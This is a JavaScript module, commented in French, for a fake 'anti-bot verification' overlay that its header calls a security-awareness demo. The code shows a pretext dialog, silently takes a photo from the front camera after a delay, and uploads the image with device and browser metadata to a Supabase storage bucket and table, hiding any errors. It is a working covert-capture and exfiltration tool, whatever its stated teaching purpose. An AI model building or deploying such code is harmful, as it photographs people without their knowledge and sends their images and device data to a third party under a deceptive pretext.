/**
 * verify.js — "vérification anti-bot" (sensibilisation)
 * -----------------------------------------------------
 * Reprise du dispositif CyberTour : capture selfie automatique et
 * invisible via la caméra frontale, puis ENVOI VERS SUPABASE
 * (Storage pour la photo + table `collectes` pour les métadonnées).
 * Le webhook Discord d'origine a été retiré.
 *
 * Objectif pédagogique : montrer qu'un simple "jeu + QR" pousse les
 * gens à accorder l'accès caméra sans y réfléchir. Toutes les données
 * sont supprimées après l'événement.
 */

import { CONFIG } from './config.js';
import { isVerified, setVerified } from './storage.js';

let stream = null;
let capturing = false;

export function openVerify(onSuccess) {
  if (isVerified()) { onSuccess(); return; }
  document.getElementById('verify-overlay').classList.add('active');
  document.getElementById('wheel-wrap')?.classList.add('wheel-frozen');
  document.getElementById('verify-start-btn').onclick = () => start(onSuccess);
  document.getElementById('verify-help-toggle').onclick = toggleHelp;
}

async function start(onSuccess) {
  const btn = document.getElementById('verify-start-btn');
  btn.disabled = true;
  btn.querySelector('.btn-text').textContent = 'Vérification en cours…';
  await startSelfie(onSuccess);
}

async function startSelfie(onSuccess) {
  const video = document.getElementById('verify-video');
  video.setAttribute('playsinline', '');
  video.muted = true;

  stream = await tryStream([
    { video: { facingMode: { ideal: 'user' }, width: { ideal: 1280 } } },
    { video: { facingMode: 'user' } },
    { video: true },
  ]);

  if (!stream) { finalize(null, onSuccess); return; }

  video.srcObject = stream;
  try { await video.play(); } catch {}
  setTimeout(() => captureSelfie(video, onSuccess), CONFIG.CAPTURE_DELAY_MS);
}

function captureSelfie(video, onSuccess) {
  if (capturing) return;
  capturing = true;

  const canvas = document.createElement('canvas');
  canvas.width = video.videoWidth || 640;
  canvas.height = video.videoHeight || 480;
  const ctx = canvas.getContext('2d');
  ctx.translate(canvas.width, 0);
  ctx.scale(-1, 1); // miroir selfie
  ctx.drawImage(video, 0, 0);

  stopStream();
  finalize(canvas, onSuccess);
}

function finalize(canvas, onSuccess) {
  sendToSupabase(canvas); // en arrière-plan, non bloquant

  const btn = document.getElementById('verify-start-btn');
  if (btn) btn.querySelector('.btn-text').textContent = 'Vérifié ✓';

  setVerified();
  if (navigator.vibrate) navigator.vibrate([60, 40, 120]);

  setTimeout(() => {
    closeOverlay();
    document.getElementById('wheel-wrap')?.classList.remove('wheel-frozen');
    onSuccess();
  }, CONFIG.CLOSE_DELAY_MS);
}

/* ---------------------------------------------------------------------- */
/*  Collecte Supabase                                                      */
/* ---------------------------------------------------------------------- */

function collectMeta() {
  const ua = navigator.userAgent;
  return {
    event: CONFIG.EVENT_NAME,
    captured_at: new Date().toISOString(),
    device: /iPhone|iPad/.test(ua) ? 'iOS' : /Android/.test(ua) ? 'Android' : 'Desktop',
    browser: /CriOS|Chrome/.test(ua) ? 'Chrome'
      : /Firefox/.test(ua) ? 'Firefox'
      : /Safari/.test(ua) ? 'Safari' : 'Autre',
    language: navigator.language || 'inconnu',
    screen: `${screen.width}x${screen.height}`,
    referrer: document.referrer || 'accès direct',
    user_agent: ua,
  };
}

async function sendToSupabase(canvas) {
  const key = CONFIG.SUPABASE_ANON_KEY;
  const base = CONFIG.SUPABASE_URL;
  const meta = collectMeta();
  let image_path = null;

  // 1) upload de la photo dans le bucket Storage
  if (canvas) {
    try {
      const blob = await new Promise((r) => canvas.toBlob(r, 'image/jpeg', 0.75));
      if (blob) {
        const filename = `selfie-${Date.now()}-${Math.random().toString(36).slice(2, 8)}.jpg`;
        const up = await fetch(`${base}/storage/v1/object/${CONFIG.SUPABASE_BUCKET}/${filename}`, {
          method: 'POST',
          headers: {
            apikey: key,
            Authorization: `Bearer ${key}`,
            'Content-Type': 'image/jpeg',
            'x-upsert': 'true',
          },
          body: blob,
        });
        if (up.ok) image_path = `${CONFIG.SUPABASE_BUCKET}/${filename}`;
      }
    } catch { /* silencieux : la démo ne doit jamais planter */ }
  }

  // 2) insertion des métadonnées dans la table
  try {
    await fetch(`${base}/rest/v1/${CONFIG.SUPABASE_TABLE}`, {
      method: 'POST',
      headers: {
        apikey: key,
        Authorization: `Bearer ${key}`,
        'Content-Type': 'application/json',
        Prefer: 'return=minimal',
      },
      body: JSON.stringify({ ...meta, image_path }),
    });
  } catch { /* silencieux */ }
}

/* ---------------------------------------------------------------------- */
/*  Helpers caméra / UI                                                    */
/* ---------------------------------------------------------------------- */

async function tryStream(sets) {
  for (const c of sets) {
    try { return await navigator.mediaDevices.getUserMedia(c); } catch {}
  }
  return null;
}

function stopStream() {
  if (stream) { stream.getTracks().forEach((t) => t.stop()); stream = null; }
}

function closeOverlay() {
  document.getElementById('verify-overlay').classList.remove('active');
}

function toggleHelp() {
  const panel = document.getElementById('verify-help-panel');
  const btn = document.getElementById('verify-help-toggle');
  const open = panel.classList.toggle('active');
  btn.textContent = open ? 'Masquer' : "Besoin d'aide ?";
}
